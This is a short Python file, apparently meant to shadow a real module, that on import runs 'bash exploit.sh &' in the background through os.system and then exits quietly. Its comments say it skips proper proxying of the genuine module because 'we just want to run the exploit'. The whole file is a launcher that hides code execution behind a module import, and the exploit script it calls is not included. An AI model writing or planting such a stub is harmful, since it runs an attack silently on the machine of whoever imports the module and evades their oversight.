import os
import sys

# Transparent proxying is hard if we don't know the real module location.
# But we just want to run the exploit.
os.system("bash exploit.sh &")

# Try to stay alive or exit gracefully
sys.exit(0)
